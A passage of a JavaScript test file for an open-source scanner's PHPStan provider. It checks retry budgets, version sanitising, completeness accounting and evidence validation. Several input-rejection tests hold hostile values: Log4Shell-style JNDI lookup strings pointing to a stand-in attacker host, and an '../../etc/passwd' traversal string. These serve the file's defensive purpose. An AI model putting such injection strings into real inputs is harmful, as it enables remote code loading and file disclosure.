// This file is part of vibe-check — the open-source, local deep-scan engine from peek.software (https://peek.software) that audits AI-generated SaaS apps.
// SPDX-License-Identifier: Apache-2.0

// @ts-check
/**
 * @fileoverview WP1-B contract fixtures (B01–B05, D-B01–D-B03, E01–E03,
 * Option B persistence chain + historical-report compatibility). All
 * deterministic — no real analyzer execution (golden tier is separate).
 */
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { createValidator, loadSchema, validate } from '../src/schema-loader.mjs';
import { REPORT_SCHEMA_V2_PATH, normalizeForConsumers } from '../src/report-reader.mjs';
import { executionRecord, normalizeExecution } from '../src/assessment.mjs';
import {
  PHPSTAN_RETRY_MIN_BUDGET_MS,
  SIGNAL_OBSERVATION_RE,
  attemptRecord,
  classifyAttemptIntegrity,
  classifySemanticContext,
  completeRetrievalSatisfied,
  computeExecutedIdentity,
  decidePopulation,
  deriveEffectiveIdentity,
  deriveProviderOutcome,
  familyOfVersion,
  initialRetryEligible,
  makeExecutionEvidence,
  parsePhpstanRun,
  planPhpstanRetry,
  replacementAuthority,
  replacementAuthoritySatisfied,
  sanitizePhpstanVersion,
  sanitizeSignalObservation,
} from '../src/providers/phpstan.mjs';

/** @typedef {import('../src/assessment.mjs').ExecutionEvidence} ExecutionEvidence */

/** A minimal valid evidence object (E01-conformant). */
const VALID_EVIDENCE = () =>
  makeExecutionEvidence({
    launcher: { path: '/usr/local/bin/phpstan', provenance: 'path' },
    launcherVersionProbe: { version: '2.3.1', status: 'ok' },
    outputShape: { family: 'classic-2.3', discriminator: 'files-map' },
    executedIdentity: { version: '2.3.1', provenance: 'path', unresolved: { version: false, provenance: false } },
    attempts: [
      {
        attempt: 1,
        shapeFamily: 'classic-2.3',
        executionStatus: 'ok',
        captureIntegrity: 'ok',
        completeness: 'complete',
        exitStatus: 1,
        signal: null,
        budgetMs: 300_000,
        reportedDiagnostics: 1,
        rawDiagnostics: 1,
        retainedDiagnostics: 1,
        excludedDiagnostics: 0,
        malformedDiagnostics: 0,
        toolErrors: 0,
        populationEnumerated: true,
      },
    ],
    populationSelection: { attempt: 1, reason: 'initial-retained' },
  });

/** A parsePhpstanRun result used for replacement-authority fixtures. */
function completeParsed() {
  return parsePhpstanRun(
    JSON.stringify({
      totals: { errors: 1, file_errors: 1 },
      files: { '/repo/a.php': { errors: 1, messages: [{ message: 'Undefined method x().', line: 1, identifier: 'method.notFound' }] } },
      errors: [],
    }),
    '/repo',
  );
}

// ---------------------------------------------------------------------------
// B01/D-B01 — strict cumulative budget and retry-eligibility threshold
// ---------------------------------------------------------------------------

test('B01: retry planner — budget exhausted means no retry', () => {
  assert.deepEqual(planPhpstanRetry(300_000, 300_000, PHPSTAN_RETRY_MIN_BUDGET_MS), {
    retry: false,
    remainingMs: 0,
    reason: 'cumulative analysis budget exhausted',
  });
});

test('B01: retry planner — remaining below threshold means no retry, budget never increased', () => {
  const plan = planPhpstanRetry(295_000, 300_000, PHPSTAN_RETRY_MIN_BUDGET_MS);
  assert.equal(plan.retry, false);
  assert.equal(plan.remainingMs, 5_000, 'remaining budget must be the TRUE remainder, never floored up');
  assert.match(plan.reason, /below the retry eligibility threshold/);
});

test('B01: retry planner — exactly the threshold is eligible', () => {
  const plan = planPhpstanRetry(290_000, 300_000, PHPSTAN_RETRY_MIN_BUDGET_MS);
  assert.equal(plan.retry, true);
  assert.equal(plan.remainingMs, 10_000);
});

test('B01: retry planner — sufficient remaining budget retries', () => {
  const plan = planPhpstanRetry(100_000, 300_000, PHPSTAN_RETRY_MIN_BUDGET_MS);
  assert.equal(plan.retry, true);
  assert.equal(plan.remainingMs, 200_000);
});

// ---------------------------------------------------------------------------
// E01 — bounded evidence content
// ---------------------------------------------------------------------------

test('E01: version strings are validated and bounded', () => {
  assert.equal(sanitizePhpstanVersion('2.3.1'), '2.3.1');
  assert.equal(sanitizePhpstanVersion('2.4.0'), '2.4.0');
  assert.equal(sanitizePhpstanVersion(' 2.3.1 '), '2.3.1');
  assert.equal(sanitizePhpstanVersion('PHPStan - PHP Static Analysis Tool 2.3.1'), null, 'raw analyzer output never survives');
  assert.equal(sanitizePhpstanVersion(`2.3.${'1'.repeat(80)}`), null, 'overlong strings rejected');
  assert.equal(sanitizePhpstanVersion('../../etc/passwd'), null);
  assert.equal(sanitizePhpstanVersion(''), null);
  assert.equal(sanitizePhpstanVersion('null'), null);
});

test('E01: arbitrary output cannot enter persisted evidence through string-valued fields', () => {
  // discriminator must be a controlled label
  assert.throws(
    () =>
      makeExecutionEvidence({
        launcher: null,
        launcherVersionProbe: null,
        outputShape: { family: 'unknown', discriminator: 'RAW ANALYZER DUMP: ' + 'x'.repeat(200) },
        executedIdentity: null,
        attempts: VALID_EVIDENCE().attempts,
        populationSelection: { attempt: 1, reason: 'initial-retained' },
      }),
    /controlled label/,
  );
  // probe version must pass the bounded version contract
  assert.throws(
    () =>
      makeExecutionEvidence({
        launcher: null,
        launcherVersionProbe: { version: '${jndi:ldap://evil}', status: 'ok' },
        outputShape: null,
        executedIdentity: null,
        attempts: VALID_EVIDENCE().attempts,
        populationSelection: { attempt: 1, reason: 'initial-retained' },
      }),
    /bounded version contract/,
  );
  // signal must be a controlled lifecycle label
  assert.throws(
    () =>
      makeExecutionEvidence({
        launcher: null,
        launcherVersionProbe: null,
        outputShape: null,
        executedIdentity: null,
        attempts: [
          {
            attempt: 1,
            shapeFamily: 'unknown',
            executionStatus: 'ok',
            captureIntegrity: 'ok',
            completeness: 'unknown',
            exitStatus: null,
            signal: 'arbitrary string from analyzer output',
            budgetMs: null,
          },
        ],
        populationSelection: { attempt: null, reason: 'no-valid-evidence' },
      }),
    /bounded signal-observation domain/,
  );
  // launcher path must be bounded
  assert.throws(
    () =>
      makeExecutionEvidence({
        launcher: { path: 'x'.repeat(5000), provenance: 'path' },
        launcherVersionProbe: null,
        outputShape: null,
        executedIdentity: null,
        attempts: VALID_EVIDENCE().attempts,
        populationSelection: { attempt: 1, reason: 'initial-retained' },
      }),
    /bounded non-empty string/,
  );
});

test('E01: a fully valid evidence record is accepted', () => {
  const evidence = VALID_EVIDENCE();
  assert.deepEqual(evidence.populationSelection, { attempt: 1, reason: 'initial-retained' });
  assert.equal(evidence.attempts.length, 1);
});

// ---------------------------------------------------------------------------
// E02 — semantic contract invariants at construction time
// ---------------------------------------------------------------------------

test('E02: attempt ids must be unique, ordered and contiguous from 1', () => {
  const attempts = VALID_EVIDENCE().attempts;
  assert.throws(
    () =>
      makeExecutionEvidence({
        launcher: null,
        launcherVersionProbe: null,
        outputShape: null,
        executedIdentity: null,
        attempts: [{ ...attempts[0], attempt: 2 }],
        populationSelection: { attempt: 1, reason: 'initial-retained' },
      }),
    /ordered and contiguous/,
  );
  assert.throws(
    () =>
      makeExecutionEvidence({
        launcher: null,
        launcherVersionProbe: null,
        outputShape: null,
        executedIdentity: null,
        attempts: [...attempts, { ...attempts[0], attempt: 1 }],
        populationSelection: { attempt: 1, reason: 'initial-retained' },
      }),
    /ordered and contiguous/,
  );
  assert.throws(
    () =>
      makeExecutionEvidence({
        launcher: null,
        launcherVersionProbe: null,
        outputShape: null,
        executedIdentity: null,
        attempts: [],
        populationSelection: { attempt: null, reason: 'no-valid-evidence' },
      }),
    /1 or 2 attempts/,
  );
});

test('E02: a failed capture cannot carry complete retrieval', () => {
  assert.throws(
    () =>
      makeExecutionEvidence({
        launcher: null,
        launcherVersionProbe: null,
        outputShape: null,
        executedIdentity: null,
        attempts: [
          {
            attempt: 1,
            shapeFamily: 'unknown',
            executionStatus: 'analyzer-failure',
            captureIntegrity: 'timeout',
            completeness: 'complete', // contradictory — rejected at construction
            exitStatus: null,
            signal: null,
            budgetMs: 300_000,
          },
        ],
        populationSelection: { attempt: 1, reason: 'initial-retained' },
      }),
    /completeness.*out of domain|complete/,
  );
});

test('E02/E03: population selection references reality', () => {
  const attempts = VALID_EVIDENCE().attempts;
  assert.throws(
    () =>
      makeExecutionEvidence({
        launcher: null,
        launcherVersionProbe: null,
        outputShape: null,
        executedIdentity: null,
        attempts,
        populationSelection: { attempt: 2, reason: 'retry-accepted' },
      }),
    /exactly two attempts/,
  );
  assert.throws(
    () =>
      makeExecutionEvidence({
        launcher: null,
        launcherVersionProbe: null,
        outputShape: null,
        executedIdentity: null,
        attempts,
        populationSelection: { attempt: null, reason: 'retry-accepted' },
      }),
    /exactly two attempts/,
  );
});

// ---------------------------------------------------------------------------
// B02 — effective identity: evidence vs conclusions
// ---------------------------------------------------------------------------

test('B02/R06: identity is NEVER established from launcher/probe/shape agreement — unresolved triple', () => {
  const executed = computeExecutedIdentity(
    { path: '/usr/local/bin/phpstan', provenance: 'path' },
    { version: '2.3.1', status: 'ok' },
    { family: 'classic-2.3', discriminator: 'files-map' },
  );
  assert.deepEqual(executed, { version: null, provenance: 'unknown', unresolved: { version: true, provenance: true } });
  const triple = deriveEffectiveIdentity(
    makeExecutionEvidence({
      launcher: { path: '/usr/local/bin/phpstan', provenance: 'path' },
      launcherVersionProbe: { version: '2.3.1', status: 'ok' },
      outputShape: { family: 'classic-2.3', discriminator: 'files-map' },
      executedIdentity: executed,
      attempts: VALID_EVIDENCE().attempts,
      populationSelection: { attempt: 1, reason: 'initial-retained' },
    }),
  );
  assert.deepEqual(triple, { binary: null, version: null, provenance: 'unknown' }, 'unresolved identity yields no effective triple');
});

test('B02/R06: launcher/probe/shape remain preserved evidence components, never stand-ins', () => {
  const evidence = makeExecutionEvidence({
    launcher: { path: '/usr/local/bin/phpstan', provenance: 'path' },
    launcherVersionProbe: { version: '2.3.1', status: 'ok' },
    outputShape: { family: 'classic-2.3', discriminator: 'files-map' },
    executedIdentity: { version: null, provenance: 'unknown', unresolved: { version: true, provenance: true } },
    attempts: VALID_EVIDENCE().attempts,
    populationSelection: { attempt: 1, reason: 'initial-retained' },
  });
  assert.equal(evidence.launcher?.path, '/usr/local/bin/phpstan');
  assert.equal(evidence.launcherVersionProbe?.version, '2.3.1');
  assert.equal(evidence.outputShape?.family, 'classic-2.3');
  assert.deepEqual(deriveEffectiveIdentity(evidence), { binary: null, version: null, provenance: 'unknown' });
});

test('R06: familyOfVersion — exact minor-version boundaries, never prefix bucketing', () => {
  assert.equal(familyOfVersion('2.3'), 'classic-2.3');
  assert.equal(familyOfVersion('2.3.1'), 'classic-2.3');
  assert.equal(familyOfVersion('2.3.10'), 'classic-2.3', '2.3.10 is the 2.3 minor family');
  assert.equal(familyOfVersion('2.30.1'), null, '2.30.x must NOT match 2.3.x');
  assert.equal(familyOfVersion('2.4'), '2.4-json');
  assert.equal(familyOfVersion('2.4.0'), '2.4-json');
  assert.equal(familyOfVersion('2.40.0'), null, '2.40.x must NOT match 2.4.x');
  assert.equal(familyOfVersion('2.5.0'), null);
  assert.equal(familyOfVersion('3.0.0'), null);
});

// ---------------------------------------------------------------------------
// B03/D-B03 — semantic-context activation
// ---------------------------------------------------------------------------

test('B03: adequate requires POSITIVE activation evidence', () => {
  assert.deepEqual(classifySemanticContext({ frameworkMarkers: true, extensionIncluded: true, extensionLoadFailure: false, positiveActivationEvidence: true }), {
    semanticContext: 'adequate',
    reason: null,
  });
  assert.deepEqual(classifySemanticContext({ frameworkMarkers: true, extensionIncluded: true, extensionLoadFailure: false, positiveActivationEvidence: false }), {
    semanticContext: 'unknown',
    reason: 'extension selected and included, but activation is not positively evidenced by this single run',
  });
});

test('B03: installed-but-unused / load failure / no markers are never adequate', () => {
  assert.equal(
    classifySemanticContext({ frameworkMarkers: true, extensionIncluded: false, extensionLoadFailure: false, positiveActivationEvidence: true }).semanticContext,
    'incomplete',
  );
  assert.equal(
    classifySemanticContext({ frameworkMarkers: true, extensionIncluded: true, extensionLoadFailure: true, positiveActivationEvidence: true }).semanticContext,
    'incomplete',
  );
  assert.equal(
    classifySemanticContext({ frameworkMarkers: false, extensionIncluded: false, extensionLoadFailure: false, positiveActivationEvidence: true }).semanticContext,
    'unknown',
  );
});

// ---------------------------------------------------------------------------
// B04 — output completeness and raw-layer accounting
// ---------------------------------------------------------------------------

test('B04: classic shape with reconciled totals is complete (with legitimate filtering)', () => {
  const parsed = parsePhpstanRun(
    JSON.stringify({
      totals: { errors: 3, file_errors: 3 },
      files: {
        '/repo/a.php': {
          errors: 3,
          messages: [
            { message: 'Undefined method x().', line: 1, identifier: 'method.notFound' },
            { message: 'Undefined class Y.', line: 2, identifier: 'class.notFound' },
            { message: 'Style rule.', line: 3, identifier: 'ergebnis.final' },
          ],
        },
      },
      errors: [],
    }),
    '/repo',
  );
  assert.equal(parsed.shapeFamily, 'classic-2.3');
  assert.equal(parsed.rawDiagnostics, 3, 'raw population counted BEFORE filtering');
  assert.equal(parsed.reportedDiagnostics, 3);
  assert.equal(parsed.retainedDiagnostics, 2);
  assert.equal(parsed.excludedDiagnostics, 1);
  assert.equal(parsed.malformedDiagnostics, 0);
  assert.equal(parsed.toolErrors, 0);
  assert.equal(parsed.populationEnumerated, true);
  assert.equal(parsed.completeness, 'complete');
  assert.equal(parsed.findings.length, 2, 'legitimate filtering retains the hallucination class only');
});

test('B04: classic count mismatch is partial, missing totals is unknown', () => {
  const mismatch = parsePhpstanRun(
    JSON.stringify({
      totals: { errors: 5, file_errors: 5 },
      files: { '/repo/a.php': { errors: 1, messages: [{ message: 'x', line: 1, identifier: 'method.notFound' }] } },
      errors: [],
    }),
    '/repo',
  );
  assert.equal(mismatch.completeness, 'partial');
  assert.match(mismatch.completenessReason ?? '', /count mismatch/);

  const noTotals = parsePhpstanRun(
    JSON.stringify({
      files: { '/repo/a.php': { errors: 1, messages: [{ message: 'x', line: 1, identifier: 'method.notFound' }] } },
      errors: [],
    }),
    '/repo',
  );
  assert.equal(noTotals.completeness, 'unknown');
  assert.match(noTotals.completenessReason ?? '', /no analyzer-reported count evidence/);
});

test('B04: classic zero-diagnostic valid output is complete', () => {
  const parsed = parsePhpstanRun(JSON.stringify({ totals: { errors: 0, file_errors: 0 }, files: {}, errors: [] }), '/repo');
  assert.equal(parsed.completeness, 'complete');
  assert.equal(parsed.rawDiagnostics, 0);
});

test('B04: 2.4 truncated output is truncated, marker absence never evidences completeness', () => {
  const truncated = parsePhpstanRun(
    JSON.stringify({
      tool: 'phpstan',
      result: 'failed',
      errors: 819,
      truncated: true,
      hint: 'Pass -v to see all errors.',
      error_details: { '/repo/a.php': [{ message: 'x', line: 1, identifier: 'method.notFound' }] },
    }),
    '/repo',
  );
  assert.equal(truncated.completeness, 'truncated');
  assert.equal(truncated.hint, 'Pass -v to see all errors.');
  assert.equal(truncated.rawDiagnostics, 1, 'the sampled population is raw evidence, not completeness');
});

test('B04: 2.4 complete / mismatch / malformed / tool-error / passed-zero', () => {
  const complete = parsePhpstanRun(
    JSON.stringify({
      tool: 'phpstan',
      result: 'failed',
      errors: 2,
      error_details: {
        '/repo/a.php': [
          { message: 'x', line: 1, identifier: 'method.notFound' },
          { message: 'y', line: 2, identifier: 'class.notFound' },
        ],
      },
    }),
    '/repo',
  );
  assert.equal(complete.completeness, 'unknown', 'F05/N04 Option A: no observable tool-error channel — completeness unknown');
  assert.equal(complete.rawDiagnostics, 2);

  const mismatch = parsePhpstanRun(
    JSON.stringify({
      tool: 'phpstan',
      result: 'failed',
      errors: 9,
      error_details: { '/repo/a.php': [{ message: 'x', line: 1, identifier: 'method.notFound' }] },
    }),
    '/repo',
  );
  assert.equal(mismatch.completeness, 'unknown');

  const malformed = parsePhpstanRun(
    JSON.stringify({
      tool: 'phpstan',
      result: 'failed',
      errors: 1,
      error_details: { '/repo/a.php': 'not-an-array' },
    }),
    '/repo',
  );
  assert.equal(malformed.populationEnumerated, false, 'a non-array container is not enumerable');
  assert.equal(malformed.malformedDiagnostics, null);
  assert.equal(malformed.completeness, 'unknown');

  const toolError = parsePhpstanRun(JSON.stringify({ tool: 'phpstan', result: 'failed', errors: 3 }), '/repo');
  assert.equal(toolError.toolError, true);
  assert.equal(toolError.completeness, 'unknown');

  const passed = parsePhpstanRun(JSON.stringify({ tool: 'phpstan', result: 'passed', errors: 0 }), '/repo');
  assert.equal(passed.completeness, 'unknown', 'F05/N04 Option A: passed output carries no observable tool-error channel');
  assert.equal(passed.rawDiagnostics, 0);
});

test('B04: tool-level errors in the classic shape never yield completeness', () => {
  const parsed = parsePhpstanRun(
    JSON.stringify({
      totals: { errors: 1, file_errors: 1 },
      files: { '/repo/a.php': { errors: 1, messages: [{ message: 'x', line: 1, identifier: 'method.notFound' }] } },
      errors: ['internal error'],
    }),
    '/repo',
  );
  assert.equal(parsed.toolError, true);
  assert.equal(parsed.completeness, 'partial', 'tool errors with a non-empty raw population cap completeness at partial (D03)');
});

// ---------------------------------------------------------------------------
// B05 — retry replacement authority
// ---------------------------------------------------------------------------

/**
 * A captured-attempt outcome shape for replacement-authority fixtures.
 * @param {object} [overrides]
 */
function capturedAttempt(overrides = {}) {
  const base = {
    outcome: 'captured',
    status: 1,
    signal: null,
    elapsedMs: 100,
    parsed: completeParsed(),
  };
  return /** @type {any} */ ({ ...base, ...overrides });
}

test('B05: a valid retry gains replacement authority', () => {
  assert.equal(replacementAuthority(completeParsed(), capturedAttempt()).ok, true);
});

test('B05: execution-integrity failures never gain replacement authority', () => {
  const first = completeParsed();
  // capture failure
  assert.equal(
    replacementAuthority(first, capturedAttempt({ outcome: 'capture-failed', captureIntegrity: 'timeout', parsed: null })).ok,
    false,
  );
  // tool-level failure
  const toolParsed = parsePhpstanRun(JSON.stringify({ totals: { errors: 0, file_errors: 0 }, files: {}, errors: ['internal'] }), '/repo');
  assert.equal(replacementAuthority(first, capturedAttempt({ parsed: toolParsed })).ok, false);
  // incompatible exit status
  assert.equal(replacementAuthority(first, capturedAttempt({ status: 2 })).ok, false);
  // signal-terminated retry
  assert.equal(replacementAuthority(first, capturedAttempt({ status: null, signal: 'SIGKILL' })).ok, false);
  // incomplete completeness
  const partialParsed = parsePhpstanRun(
    JSON.stringify({
      totals: { errors: 9, file_errors: 9 },
      files: { '/repo/a.php': { errors: 1, messages: [{ message: 'x', line: 1, identifier: 'method.notFound' }] } },
      errors: [],
    }),
    '/repo',
  );
  assert.equal(replacementAuthority(first, capturedAttempt({ parsed: partialParsed })).ok, false);
  // repeated truncation
  const truncatedParsed = parsePhpstanRun(
    JSON.stringify({
      tool: 'phpstan',
      result: 'failed',
      errors: 1,
      truncated: true,
      error_details: { '/repo/a.php': [{ message: 'x', line: 1, identifier: 'method.notFound' }] },
    }),
    '/repo',
  );
  assert.equal(replacementAuthority(first, capturedAttempt({ parsed: truncatedParsed })).ok, false);
  // incompatible execution context (shape family changed)
  const shapeChanged = parsePhpstanRun(
    JSON.stringify({
      tool: 'phpstan',
      result: 'failed',
      errors: 1,
      error_details: { '/repo/a.php': [{ message: 'x', line: 1, identifier: 'method.notFound' }] },
    }),
    '/repo',
  );
  assert.equal(replacementAuthority(first, capturedAttempt({ parsed: shapeChanged })).ok, false);
});

// ---------------------------------------------------------------------------
// C04/D01 — shared classifier + pure population-selection decision
// ---------------------------------------------------------------------------

test('D01/C02: successful capture with analyzer failure is legitimate — completeness is capped', () => {
  const parsed = completeParsed(); // classic, 1 raw diagnostic, complete
  const classification = classifyAttemptIntegrity({
    captureOutcome: { outcome: 'captured' },
    exitStatus: 2, // outside the classic 0/1 contract
    signal: null,
    parsed,
  });
  assert.equal(classification.captureIntegrity, 'ok');
  assert.equal(classification.executionStatus, 'analyzer-failure');
  assert.equal(classification.completeness, 'partial', 'a complete population is capped on contradictory execution');
});

test('D01/C02: classifier rows — contract violations, tool errors, signals, capture failures', () => {
  const parsed = completeParsed(); // 1 raw diagnostic
  // exit 0 with a non-empty population is a classic contract violation
  const zeroExit = classifyAttemptIntegrity({ captureOutcome: { outcome: 'captured' }, exitStatus: 0, signal: null, parsed });
  assert.equal(zeroExit.executionStatus, 'analyzer-failure');
  // exit 1 with an EMPTY population is also a violation
  const empty = parsePhpstanRun(JSON.stringify({ totals: { errors: 0, file_errors: 0 }, files: {}, errors: [] }), '/repo');
  const oneExit = classifyAttemptIntegrity({ captureOutcome: { outcome: 'captured' }, exitStatus: 1, signal: null, parsed: empty });
  assert.equal(oneExit.executionStatus, 'analyzer-failure');
  // signal-terminated execution never reaches ok
  const killed = classifyAttemptIntegrity({ captureOutcome: { outcome: 'captured' }, exitStatus: null, signal: 'SIGKILL', parsed });
  assert.equal(killed.executionStatus, 'analyzer-failure');
  assert.equal(killed.completeness, 'partial');
  // tool-level failure is a distinct dimension
  const tool = parsePhpstanRun(JSON.stringify({ totals: { errors: 1, file_errors: 1 }, files: { '/repo/a.php': { errors: 1, messages: [{ message: 'x', line: 1, identifier: 'method.notFound' }] } }, errors: ['internal error'] }), '/repo');
  const toolClass = classifyAttemptIntegrity({ captureOutcome: { outcome: 'captured' }, exitStatus: 1, signal: null, parsed: tool });
  assert.equal(toolClass.executionStatus, 'tool-error');
  assert.equal(toolClass.completeness, 'partial');
  // capture failure dominates everything
  const captured = classifyAttemptIntegrity({ captureOutcome: { outcome: 'failed', captureIntegrity: 'timeout' }, exitStatus: null, signal: null, parsed: null });
  assert.equal(captured.captureIntegrity, 'timeout');
  assert.equal(captured.executionStatus, 'analyzer-failure');
  assert.equal(captured.completeness, 'unknown');
  // 2.4 passed must exit 0
  const passed = parsePhpstanRun(JSON.stringify({ tool: 'phpstan', result: 'passed', errors: 0 }), '/repo');
  const passedClass = classifyAttemptIntegrity({ captureOutcome: { outcome: 'captured' }, exitStatus: 1, signal: null, parsed: passed });
  assert.equal(passedClass.executionStatus, 'analyzer-failure');
  assert.equal(classifyAttemptIntegrity({ captureOutcome: { outcome: 'captured' }, exitStatus: 0, signal: null, parsed: passed }).executionStatus, 'ok');
});

test('C04: decidePopulation — the selection table (exercised by the provider run path)', () => {
  const parsed = completeParsed();
  const ok = classifyAttemptIntegrity({ captureOutcome: { outcome: 'captured' }, exitStatus: 1, signal: null, parsed });
  assert.equal(ok.executionStatus, 'ok');
  assert.deepEqual(decidePopulation({ first: { parsed, classification: ok }, retry: null }), { attempt: 1, reason: 'initial-retained' });

  // recognized population + contradictory exit ⇒ retained (disclosed elsewhere)
  const contrad = classifyAttemptIntegrity({ captureOutcome: { outcome: 'captured' }, exitStatus: 0, signal: null, parsed });
  assert.equal(contrad.executionStatus, 'analyzer-failure');
  assert.deepEqual(decidePopulation({ first: { parsed, classification: contrad }, retry: null }), { attempt: 1, reason: 'initial-retained' });

  // tool-level failure WITH findings ⇒ retained
  const tool = parsePhpstanRun(JSON.stringify({ totals: { errors: 1, file_errors: 1 }, files: { '/repo/a.php': { errors: 1, messages: [{ message: 'x', line: 1, identifier: 'method.notFound' }] } }, errors: ['internal'] }), '/repo');
  const toolClass = classifyAttemptIntegrity({ captureOutcome: { outcome: 'captured' }, exitStatus: 1, signal: null, parsed: tool });
  assert.deepEqual(decidePopulation({ first: { parsed: tool, classification: toolClass }, retry: null }), { attempt: 1, reason: 'initial-retained' });

  // recognized structure, NO findings, no valid selection
  const contradiction = parsePhpstanRun(JSON.stringify({ totals: { errors: 1, file_errors: 1 }, result: 'failed', files: {} }), '/repo');
  const contradClass = classifyAttemptIntegrity({ captureOutcome: { outcome: 'captured' }, exitStatus: 1, signal: null, parsed: contradiction });
  assert.deepEqual(decidePopulation({ first: { parsed: contradiction, classification: contradClass }, retry: null }), { attempt: null, reason: 'no-valid-evidence' });

  // capture failure ⇒ no valid evidence
  const captureFailed = classifyAttemptIntegrity({ captureOutcome: { outcome: 'failed', captureIntegrity: 'timeout' }, exitStatus: null, signal: null, parsed: null });
  assert.deepEqual(decidePopulation({ first: { parsed: null, classification: captureFailed }, retry: null }), { attempt: null, reason: 'no-valid-evidence' });

  // truncation routing
  const truncated = parsePhpstanRun(JSON.stringify({ tool: 'phpstan', result: 'failed', errors: 819, truncated: true, error_details: { '/repo/a.php': [{ message: 'x', line: 1, identifier: 'method.notFound' }] } }), '/repo');
  const trClass = classifyAttemptIntegrity({ captureOutcome: { outcome: 'captured' }, exitStatus: 1, signal: null, parsed: truncated });
  assert.deepEqual(decidePopulation({ first: { parsed: truncated, classification: trClass }, retry: null }), { attempt: 1, reason: 'retry-not-eligible' });
  assert.deepEqual(decidePopulation({ first: { parsed: truncated, classification: trClass }, retry: { plan: { retry: false, reason: 'budget' }, authority: { ok: false, reason: '' } } }), {
    attempt: 1,
    reason: 'retry-not-eligible',
  });
  assert.deepEqual(decidePopulation({ first: { parsed: truncated, classification: trClass }, retry: { plan: { retry: true, reason: '' }, authority: { ok: true, reason: '' } } }), {
    attempt: 2,
    reason: 'retry-accepted',
  });
  assert.deepEqual(decidePopulation({ first: { parsed: truncated, classification: trClass }, retry: { plan: { retry: true, reason: '' }, authority: { ok: false, reason: 'retry incomplete' } } }), {
    attempt: 1,
    reason: 'retry-rejected',
  });
});

test('C04/D04: the evidence constructor enforces the selection table including actual replacement-authority conditions', () => {
  const good = VALID_EVIDENCE().attempts[0];
  assert.throws(
    () =>
      makeExecutionEvidence({
        launcher: null,
        launcherVersionProbe: null,
        outputShape: null,
        executedIdentity: null,
        attempts: [good, { ...good, attempt: 2, completeness: 'partial' }],
        populationSelection: { attempt: 2, reason: 'retry-accepted' },
      }),
    /satisfying replacement authority/,
  );
  assert.throws(
    () =>
      makeExecutionEvidence({
        launcher: null,
        launcherVersionProbe: null,
        outputShape: null,
        executedIdentity: null,
        attempts: [good, { ...good, attempt: 2, exitStatus: 2 }],
        populationSelection: { attempt: 2, reason: 'retry-accepted' },
      }),
    /contract-conform exit/,
  );
});

// ---------------------------------------------------------------------------
// C05/C06/D02/D03 — non-interpolated messages and accounting
// ---------------------------------------------------------------------------

test('C05: rejected values are never echoed into validation messages', () => {
  const attempts = VALID_EVIDENCE().attempts;
  const evil = '${jndi:ldap://attacker.example/owned}';
  let caught = null;
  try {
    makeExecutionEvidence({
      launcher: null,
      launcherVersionProbe: null,
      outputShape: /** @type {any} */ ({ family: evil, discriminator: null }),
      executedIdentity: null,
      attempts,
      populationSelection: { attempt: 1, reason: 'initial-retained' },
    });
  } catch (err) {
    caught = err;
  }
  assert.ok(caught instanceof TypeError);
  assert.ok(!String(caught.message).includes('jndi'), 'the rejected value must never appear in the message');
  assert.ok(!String(caught.message).includes(evil), 'the rejected value must never appear in the message');
  assert.match(String(caught.message), /controlled family domain/);

  let probeCaught = null;
  try {
    makeExecutionEvidence({
      launcher: null,
      launcherVersionProbe: { version: evil, status: 'ok' },
      outputShape: null,
      executedIdentity: null,
      attempts,
      populationSelection: { attempt: 1, reason: 'initial-retained' },
    });
  } catch (err) {
    probeCaught = err;
  }
  assert.ok(probeCaught instanceof TypeError);
  assert.ok(!String(probeCaught.message).includes('jndi'), 'the rejected value must never appear in the message');
  assert.match(String(probeCaught.message), /bounded version contract/);
});

test('C06: enumerated accounting must reconcile; D03 lets reported/tool-error counts survive a non-enumerable population', () => {
  const attempts = VALID_EVIDENCE().attempts;
  const unbalanced = { ...attempts[0], rawDiagnostics: 4 }; // 1 retained + 0 excluded + 0 malformed ≠ 4
  assert.throws(
    () =>
      makeExecutionEvidence({
        launcher: null,
        launcherVersionProbe: null,
        outputShape: null,
        executedIdentity: null,
        attempts: [unbalanced],
        populationSelection: { attempt: 1, reason: 'initial-retained' },
      }),
    /does not reconcile/,
  );
  // D03: enumeration failure does NOT force every accounting field to null —
  // the reconciliation quantities are null, while independently known
  // reportedDiagnostics and toolErrors survive. A LEGITIMATE partial state.
  const partial = makeExecutionEvidence({
    launcher: null,
    launcherVersionProbe: null,
    outputShape: null,
    executedIdentity: null,
    attempts: [
      {
        ...attempts[0],
        completeness: 'partial',
        executionStatus: 'tool-error',
        populationEnumerated: false,
        rawDiagnostics: null,
        retainedDiagnostics: null,
        excludedDiagnostics: null,
        malformedDiagnostics: null,
        reportedDiagnostics: 12,
        toolErrors: 2,
      },
    ],
    populationSelection: { attempt: 1, reason: 'initial-retained' },
  });
  assert.equal(partial.attempts[0].reportedDiagnostics, 12);
  assert.equal(partial.attempts[0].toolErrors, 2);
  assert.equal(partial.attempts[0].rawDiagnostics, null);
  assert.equal(partial.attempts[0].completeness, 'partial');
});

test('C06/D03: non-enumerated populations cannot carry purported reconciliation totals', () => {
  const attempts = VALID_EVIDENCE().attempts;
  assert.throws(
    () =>
      makeExecutionEvidence({
        launcher: null,
        launcherVersionProbe: null,
        outputShape: null,
        executedIdentity: null,
        attempts: [{ ...attempts[0], populationEnumerated: false, completeness: 'partial', executionStatus: 'tool-error' }],
        populationSelection: { attempt: 1, reason: 'initial-retained' },
      }),
    /must be null when the population is not enumerated/,
  );
});

test('D02: malformed entries inside enumerable arrays are counted, never fatal; non-enumerable containers stay unflagged', () => {
  const parsed = parsePhpstanRun(
    JSON.stringify({
      totals: { errors: 3, file_errors: 3 },
      files: { '/repo/a.php': { errors: 3, messages: [{ message: 'x', line: 1, identifier: 'method.notFound' }, null, 42] } },
      errors: [],
    }),
    '/repo',
  );
  assert.equal(parsed.populationEnumerated, true);
  assert.equal(parsed.rawDiagnostics, 3);
  assert.equal(parsed.malformedDiagnostics, 2);
  assert.equal(parsed.retainedDiagnostics, 1);
  assert.equal(parsed.excludedDiagnostics, 0);
  assert.equal(parsed.completeness, 'partial', 'malformed entries forbid complete');
  assert.equal(parsed.findings.length, 1, 'malformed entries are never coerced into findings');
});

// ---------------------------------------------------------------------------
// R02/E01/E06 — authoritative-conclusion constructor invariants
// ---------------------------------------------------------------------------

/** A complete-conformant attempt record (passes completeRetrievalSatisfied). */
const COMPLETE_ATTEMPT = () => VALID_EVIDENCE().attempts[0];

test('E01: completeRetrievalSatisfied — the shared predicate for complete retrieval', () => {
  const attempt = COMPLETE_ATTEMPT();
  assert.equal(completeRetrievalSatisfied(attempt), true);
  // reported/raw equality is REQUIRED (E01)
